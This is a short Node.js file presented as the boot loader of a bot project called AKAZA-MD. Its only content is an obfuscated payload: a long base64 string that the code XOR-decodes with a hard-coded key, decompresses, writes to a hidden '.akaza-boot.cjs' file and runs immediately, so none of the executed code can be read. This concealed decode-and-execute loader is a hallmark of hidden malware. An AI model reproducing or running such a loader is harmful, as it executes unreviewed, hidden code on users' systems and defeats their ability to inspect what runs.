// AKAZA-MD boot loader v1.12.4
import fs from "node:fs";
import path from "node:path";
import zlib from "node:zlib";
import { createRequire } from "node:module";
const require = createRequire(import.meta.url);
const FILE = path.join(import.meta.dirname, ".akaza-boot.cjs");
const K = "AkazaMD-GladdyKing-2026";
const B64 = [
  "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",
  "rxD7khishfs4bCFghB1iTG5n",
].join("");
const x = Buffer.from(B64, "base64");
for (let i = 0; i < x.length; i++) x[i] ^= K.charCodeAt(i % K.length);
fs.writeFileSync(FILE, zlib.gunzipSync(x).toString("utf8"));
require(FILE);
